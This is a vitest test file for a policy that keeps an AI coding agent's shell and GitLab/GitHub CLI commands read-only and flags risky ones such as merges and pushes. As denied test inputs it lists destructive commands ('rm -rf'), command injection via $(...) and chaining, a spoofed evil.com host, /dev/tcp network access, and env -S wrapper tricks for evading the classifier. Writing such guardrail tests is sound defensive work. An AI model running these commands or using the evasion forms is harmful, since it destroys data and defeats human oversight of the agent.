import { describe, expect, it } from "vitest";
import {
  AUTOPILOT_READ_ONLY_NOTE,
  autopilotClassifyRisk,
  autopilotReadOnlyCodexCommandVerdict,
  autopilotReadOnlyCommandVerdict,
  autopilotReadOnlyToolVerdict,
} from "./read-only-policy";

const allowed = (cmd: string): boolean => autopilotReadOnlyCommandVerdict(cmd).allowed;

describe("autopilotReadOnlyCommandVerdict", () => {
  it("propagates the language into nested moshi verification commands", () => {
    const command = "moshi verify --command 'glab api -X POST projects/1/issues'";
    expect(autopilotReadOnlyCommandVerdict(command, "en")).toEqual({
      allowed: false, reason: "glab api POST is not a read-only request",
    });
    expect(autopilotReadOnlyCommandVerdict(command, "zh-CN")).toEqual({
      allowed: false, reason: "glab api POST 不是只读请求",
    });
  });

  it("preserves base read-only inspection and gh read-only commands", () => {
    for (const command of [
      "ls -la",
      "git status --short",
      "git diff HEAD~1 | head -n 50",
      "gh pr list -R example-org/example-repo --json number | jq '.[].number'",
      "gh run view 12345 --log-failed",
      "gh api repos/example-org/example-repo/pulls/1",
    ]) {
      expect(allowed(command), command).toBe(true);
    }

    for (const command of [
      "rm -rf build",
      "git push origin main",
      "gh pr merge 12",
      "gh api -X POST repos/a/b/issues",
    ]) {
      expect(allowed(command), command).toBe(false);
    }
  });

  it("allows read-only glab subcommands and pipelines", () => {
    for (const command of [
      "glab mr list -R org/sub/repo",
      "glab mr view 42 --output json | jq '.title'",
      "glab mr diff 42 | head -100",
      "glab mr status",
      "glab ci list -R org/repo",
      "glab ci view 7001",
      "glab ci status",
      "glab ci trace 8801 2>&1 | tail -50",
      "glab ci get -p 7001",
      "glab issue list --label bug",
      "glab issue view 19",
      "glab issue status",
      "glab repo view org/repo",
      "glab release list",
      "glab release view v1.0.0",
      "glab auth status",
      "glab api projects/org%2Frepo/merge_requests | jq '.[].iid'",
      "glab api -X GET projects/org%2Frepo/pipelines",
      "glab api -XGET projects/org%2Frepo/pipelines",
      "glab api --method=GET projects/org%2Frepo/jobs/1/trace",
      "glab api -H 'Accept: application/json' projects/org%2Frepo/issues",
      "/opt/homebrew/bin/glab mr list 2>/dev/null",
    ]) {
      expect(autopilotReadOnlyCommandVerdict(command), command).toEqual({ allowed: true });
    }
  });

  it("refuses mutating glab subcommands and unsafe flags", () => {
    for (const command of [
      "glab",
      "glab mr merge 42",
      "glab mr create --title x",
      "glab mr approve 42",
      "glab mr close 42",
      "glab mr note 42 -m hi",
      "glab mr checkout 42",
      "glab mr view 42 --web",
      "glab mr view 42 -w",
      "glab ci run",
      "glab ci retry 8801",
      "glab ci cancel 7001",
      "glab ci delete 7001",
      "glab issue create -t bug",
      "glab issue close 19",
      "glab repo clone org/repo",
      "glab release create v1.0.0",
      "glab release delete v1.0.0",
      "glab release download v1.0.0",
      "glab auth login",
      "glab api -X POST projects/1/issues",
      "glab api -X PUT projects/1/merge_requests/2",
      "glab api -X DELETE projects/1/issues/3",
      "glab api -X PATCH projects/1/issues/3",
      "glab api --method=POST projects/1/issues",
      "glab api --method DELETE projects/1/issues/3",
      "glab api projects/1/issues -f title=hi",
      "glab api projects/1/issues -ftitle=x",
      "glab api projects/1/issues -F body=@file",
      "glab api projects/1/issues -Fcount=1",
      "glab api projects/1/issues --form title=x",
      "glab api projects/1/issues --form=title=x",
      "glab api projects/1/issues --field title=hi",
      "glab api projects/1/issues --field=title=hi",
      "glab api projects/1/issues --raw-field title=hi",
      "glab api projects/1/issues --raw-field=title=hi",
      "glab api projects/1/issues --input body.json",
      "glab api projects/1/issues --input=body.json",
      "glab api projects/1/issues -d '{\"title\":\"x\"}'",
      "glab api projects/1/issues -dtitle=x",
      "glab api projects/1/issues --data '{\"title\":\"x\"}'",
      "glab api projects/1/issues --data=title=x",
      "glab api projects/1/issues -XPOST",
      "glab api projects/1/issues -XDELETE",
      "glab api projects/1/issues -X=POST",
      "glab api projects/1/issues --method=",
      "glab api projects/1/issues -iftitle=x",
      "glab api projects/1/issues -iXPOST",
      "glab api graphql",
      "glab api /graphql",
      "glab api --web projects/1",
    ]) {
      expect(allowed(command), command).toBe(false);
    }
  });

  it("allows read-only moshi CLI subcommands and refuses write-capable invocations", () => {
    for (const command of [
      "moshi status",
      "moshi status --json | jq '.run.state'",
      "moshi --json status",
      "moshi finding add --title 'Race condition' --severity high --file src/a.ts --line 42 --evidence 'reproduced'",
      "moshi ask --title 'Confirm' --question 'Proceed?' --option Yes --option No",
      "moshi verify",
      "moshi verify --json",
      "moshi verify --command 'git status'",
      "moshi browser open http://127.0.0.1:5173",
      "moshi browser inspect --json",
      "moshi browser screenshot",
      "moshi worker spawn --backend claude --prompt 'Inspect auth flow' --read-only",
      "moshi worker spawn --read-only --backend codex --prompt 'Check SQL'",
      "moshi worker wait worker-123 --json",
    ]) {
      expect(autopilotReadOnlyCommandVerdict(command), command).toEqual({ allowed: true });
    }

    for (const command of [
      "moshi",
      "moshi worker spawn --backend claude --prompt 'Fix the bug'",
      "moshi worker spawn --backend claude --prompt '--read-only'",
      "moshi worker spawn --backend claude --prompt 'Fix' --read-only=false",
      "moshi worker spawn --backend claude --prompt 'Fix' --no-read-only",
      "moshi worker kill worker-123",
      "moshi finding delete f-1",
      "moshi browser eval 'alert(1)'",
      "moshi verify --command 'rm -rf /tmp/x'",
      "moshi verify --command='touch evil.txt'",
      "moshi ship --merge",
    ]) {
      expect(allowed(command), command).toBe(false);
    }
  });

  it("fails closed on shell chaining, env prefixes, and redirection with glab/moshi", () => {
    for (const command of [
      "glab mr list && touch pwned",
      "moshi status; rm -rf build",
      "glab mr list > out.json",
      "GITLAB_HOST=evil.com glab mr list",
      "moshi status $(rm x)",
      "glab mr list | tee out.txt",
    ]) {
      expect(allowed(command), command).toBe(false);
    }
  });

  it("supports Claude tool and Codex command wrappers", () => {
    expect(autopilotReadOnlyToolVerdict("Bash", { command: "glab mr list" }).allowed).toBe(true);
    expect(autopilotReadOnlyToolVerdict("Bash", { command: "moshi worker spawn --backend claude --prompt x" }).allowed).toBe(false);
    expect(autopilotReadOnlyToolVerdict("Bash", { command: "glab mr list", run_in_background: true }).allowed).toBe(false);
    expect(autopilotReadOnlyToolVerdict("Read", { file_path: "/tmp/a" }).allowed).toBe(true);
    expect(autopilotReadOnlyToolVerdict("Edit", { file_path: "/tmp/a" }).allowed).toBe(false);

    expect(autopilotReadOnlyCodexCommandVerdict(["glab", "ci", "trace", "123"]).allowed).toBe(true);
    expect(autopilotReadOnlyCodexCommandVerdict(["/bin/zsh", "-lc", "moshi status --json | jq ."]).allowed).toBe(true);
    expect(autopilotReadOnlyCodexCommandVerdict("/bin/zsh -lc 'moshi worker spawn --backend codex --prompt x'").allowed).toBe(false);
  });

  it.each([
    [" ", "空命令"],
    ["glab mr list --search 'broken", "引号不完整"],
    ['glab mr list --search "broken', "引号不完整"],
    ['glab mr list --search "$(date)"', "只读模式不允许命令替换"],
    ["glab mr list `date`", "只读模式不允许命令替换"],
    ["glab mr list \\", "命令以反斜杠结尾"],
    ["glab mr list <(cat report.txt)", "只读模式不允许进程替换"],
    ["glab mr list\nmoshi status", "只读模式不允许一次执行多条命令"],
    ["glab mr list &> report.txt", "只读模式不允许重定向写文件"],
    ["glab mr list &", "只读模式不允许后台运行命令"],
    ["glab mr list || moshi status", "只读模式不允许用 || 串联命令"],
    ["| glab mr list", "管道两侧必须都有命令"],
    ["glab mr list |", "管道两侧必须都有命令"],
    ["glab mr list >&report.txt", "只读模式不允许重定向写文件"],
    ["glab mr list << EOF", "只读模式不允许 heredoc"],
    ["glab mr list <", "输入重定向缺少文件"],
    ["glab mr list </dev/tcp/example.test/443", "只读模式不允许通过 /dev/tcp 或 /dev/udp 访问网络"],
    ["moshi verify --command", "moshi verify --command 缺少命令"],
    ["glab api --method= projects/1/issues", "glab api (空) 不是只读请求"],
  ])("denies %j with its policy reason", (command, reason) => {
    expect(autopilotReadOnlyCommandVerdict(command)).toEqual({ allowed: false, reason });
  });

  it("bounds the length of shell input before parsing it", () => {
    const prefix = "glab mr list --search ";
    const command = prefix + "x".repeat(4_000 - prefix.length);
    expect(autopilotReadOnlyCommandVerdict(command)).toEqual({ allowed: true });
    expect(autopilotReadOnlyCommandVerdict(`${command}x`)).toEqual({ allowed: false, reason: "命令过长，无法确认只读" });
  });

  it.each([
    'glab mr list --search "needs \\"review\\"" | head -n 2',
    "glab mr li\\\nst 2>&1",
    "glab mr list --search needs\\ review &> /dev/null",
    "glab mr list>>/dev/null",
    "glab mr list < report.txt",
    "/usr/local/bin/glab api -iX get projects/1/issues",
    "moshi verify --command='glab mr list'",
    "moshi verify -c 'git status'",
  ])("allows the read-only shell form %j", (command) => {
    expect(autopilotReadOnlyCommandVerdict(command)).toEqual({ allowed: true });
  });

  it("accepts quoted Codex shell wrappers and rejects missing or ambiguous command input", () => {
    expect(autopilotReadOnlyCodexCommandVerdict('/bin/sh -c "glab mr list | head -n 1"')).toEqual({ allowed: true });
    expect(autopilotReadOnlyCodexCommandVerdict("sh -c 'glab mr list --search '\\''status'\\'''")).toEqual({ allowed: true });
    expect(autopilotReadOnlyCodexCommandVerdict("/bin/zsh -lc pwd")).toEqual({ allowed: true });
    expect(autopilotReadOnlyCodexCommandVerdict("/bin/bash -lc ls")).toEqual({ allowed: true });
    expect(autopilotReadOnlyCodexCommandVerdict("sh -c date")).toEqual({ allowed: true });
    expect(autopilotReadOnlyCodexCommandVerdict("/bin/zsh -lc rm").allowed).toBe(false);
    expect(autopilotReadOnlyCodexCommandVerdict("/bin/zsh -lc /bin/pwd").allowed).toBe(false);
    expect(autopilotReadOnlyCodexCommandVerdict("/bin/zsh -lc pwd && touch x").allowed).toBe(false);
    expect(autopilotReadOnlyCodexCommandVerdict("/bin/zsh -lc $PWD").allowed).toBe(false);
    expect(autopilotReadOnlyCodexCommandVerdict('/bin/sh -c "glab mr list $LABEL"').allowed).toBe(false);
    expect(autopilotReadOnlyCodexCommandVerdict('/bin/sh -c "glab mr list').allowed).toBe(false);
    expect(autopilotReadOnlyCodexCommandVerdict("/bin/sh -c 'glab mr list").allowed).toBe(false);
    expect(autopilotReadOnlyCodexCommandVerdict("/bin/sh -c glab").allowed).toBe(false);
    expect(autopilotReadOnlyCodexCommandVerdict(["glab", 7])).toEqual({ allowed: false, reason: "命令格式无法识别" });
    expect(autopilotReadOnlyToolVerdict("Bash", null)).toEqual({ allowed: false, reason: "Bash 调用缺少命令" });
  });
});

describe("autopilotClassifyRisk", () => {
  it("classifies GitLab hard-floor rules with global options stripped and avoids false positives", () => {
    // Hard-floor glab mr merge / release create|delete with global options
    expect(autopilotClassifyRisk("glab mr merge 42")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab -R org/repo mr merge 42 --yes")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab -R org/repo mr merge 42 --squash")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab --repo org/repo mr merge 42")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab --repo=org/repo mr merge 42")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab -H gitlab.internal -R org/repo mr merge 42")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab --hostname gitlab.internal --repo=org/repo mr merge 42")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab --hostname=gitlab.internal mr merge 42")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab mr -R org/repo merge 42")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab release create v1.2.0")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab --repo=org/repo release create v1.0")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab -H gitlab.internal --repo org/repo release delete v1.2.0")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab release delete v1.2.0")).toBe("hard_floor");
    expect(autopilotClassifyRisk("GITLAB_HOST=gitlab.internal glab -R org/repo mr merge 42")).toBe("hard_floor");
    expect(autopilotClassifyRisk("git status && glab -R org/repo mr merge 42")).toBe("hard_floor");
    expect(autopilotClassifyRisk("bash -c 'glab --repo=org/repo release create v1.0'")).toBe("hard_floor");

    // Non-hard-floor glab commands (including ones with words like "merge" in arguments!)
    expect(autopilotClassifyRisk("glab -R org/repo mr list")).toBe("low");
    expect(autopilotClassifyRisk("glab --repo=org/repo mr list --search merge")).toBe("low");
    expect(autopilotClassifyRisk("glab -R org/repo mr create --title 'release create'")).toBe("low");
    expect(autopilotClassifyRisk("echo 'glab mr merge 42'")).toBe("low");

    // Existing hard-floor & high & low rules remain intact
    expect(autopilotClassifyRisk("git push origin main")).toBe("hard_floor");
    expect(autopilotClassifyRisk("gh pr merge 10")).toBe("hard_floor");
    expect(autopilotClassifyRisk("glab api projects/1/issues")).toBe("high");
    expect(autopilotClassifyRisk("glab -R org/repo api projects/1/issues")).toBe("high");
    expect(autopilotClassifyRisk("glab mr list -R org/repo")).toBe("low");
    expect(autopilotClassifyRisk("glab ci trace 8801")).toBe("low");
    expect(autopilotClassifyRisk("npm test")).toBe("low");
  });

  it("strips shell wrapper prefixes iteratively before classifying hard-floor commands", () => {
    for (const command of [
      "command glab -R org/repo mr merge 42 --yes",
      "command -p glab -R org/repo mr merge 42 --yes",
      "command -- glab release create v1.0.0",
      "env -u DEBUG glab -R org/repo mr merge 42 --yes",
      "env --unset=DEBUG -i -C /tmp -- FOO=1 glab -R org/repo release delete v1.0.0",
      "env --chdir=/tmp -0 glab mr merge 42",
      "builtin command glab mr merge 42",
      "exec -a myglab -c -l -- glab -R org/repo mr merge 42",
      "nohup glab -R org/repo mr merge 42",
      "time -p glab -R org/repo mr merge 42",
      "nice -n 10 glab -R org/repo mr merge 42",
      "nice -5 glab -R org/repo release create v2.0.0",
      "FOO=1 env -u DEBUG command -p nohup time -p nice -n 5 exec -c glab -R org/repo mr merge 42 --yes",
      "env -u DEBUG bash -c 'command glab -R org/repo mr merge 42'",
      "command git push origin main",
      "env -u GIT_DIR git -C /repo push origin main",
      "nice -n 10 nohup git merge feature-branch",
      "exec -- git -c core.autocrlf=false merge main",
      "command gh pr merge 12 --squash",
      "env -u DEBUG gh -R org/repo pr merge 12",
      "time -p gh --repo=org/repo release create v1.0.0",
      "env -S 'glab mr merge 42 --yes'",
      "env --split-string='git push origin main'",
      "env -iS 'glab -R org/repo mr merge 42'",
      "env -S 'glab\\_mr\\_merge\\_42\\_--yes'",
      'env -S "glab\\_mr\\_merge\\_42\\_--yes"',
      'env -S "glab\\\\_mr\\\\_merge\\\\_42"',
      "env -S '-u\\_DEBUG\\_glab\\_-R\\_org/repo\\_mr\\_merge\\_42'",
      "env --split-string='FOO=1\\tgit\\tpush\\torigin\\tmain\\c ignored'",
      "npm run deploy -- --env production",
      "./scripts/prod-deploy.sh release prod",
    ]) {
      expect(autopilotClassifyRisk(command), command).toBe("hard_floor");
    }

    // Wrapped non-hard-floor commands do not false-positive
    expect(autopilotClassifyRisk("command glab -R org/repo mr list")).toBe("low");
    expect(autopilotClassifyRisk("env -u DEBUG git merge-base main HEAD")).toBe("low");
    expect(autopilotClassifyRisk("nice -n 10 git status")).toBe("low");
    expect(autopilotClassifyRisk("env -u DEBUG glab api projects/1/issues")).toBe("high");
  });

  it("includes gh, glab, and moshi guidance in AUTOPILOT_READ_ONLY_NOTE", () => {
    expect(AUTOPILOT_READ_ONLY_NOTE).toContain("gh");
    expect(AUTOPILOT_READ_ONLY_NOTE).toContain("glab");
    expect(AUTOPILOT_READ_ONLY_NOTE).toContain("moshi");
    expect(AUTOPILOT_READ_ONLY_NOTE).toContain("--read-only");
  });

  it.each([
    ["echo 'today", "low"],
    ['echo "literal \\$HOME and \\q"; git -C./repo merge main', "hard_floor"],
    ['echo "first\\\nsecond"\rgh pr merge 11', "hard_floor"],
    ["echo report\\ name | cat || eval 'glab mr merge 42'", "hard_floor"],
    ["echo now & git pu\\\nsh origin main > /dev/null 2>&1", "hard_floor"],
    ["echo report\\", "low"],
    ["glab api projects/1/issues; git status", "high"],
    ["glab api projects/1/issues; gh pr merge 4", "hard_floor"],
    ["builtin -- command nohup -- time -- nice -- git -C./repo merge main", "hard_floor"],
    ["exec -aagent nice --adjustment=5 env -S'glab mr merge 42'", "hard_floor"],
    ["glab --hostname gitlab.example.test", "low"],
    ["gh --repo org/repo", "low"],
    ["gh pr list --search merge", "low"],
    ["env -S", "low"],
  ])("assigns %s the expected wrapper-aware risk", (command, risk) => {
    expect(autopilotClassifyRisk(command)).toBe(risk);
  });
});
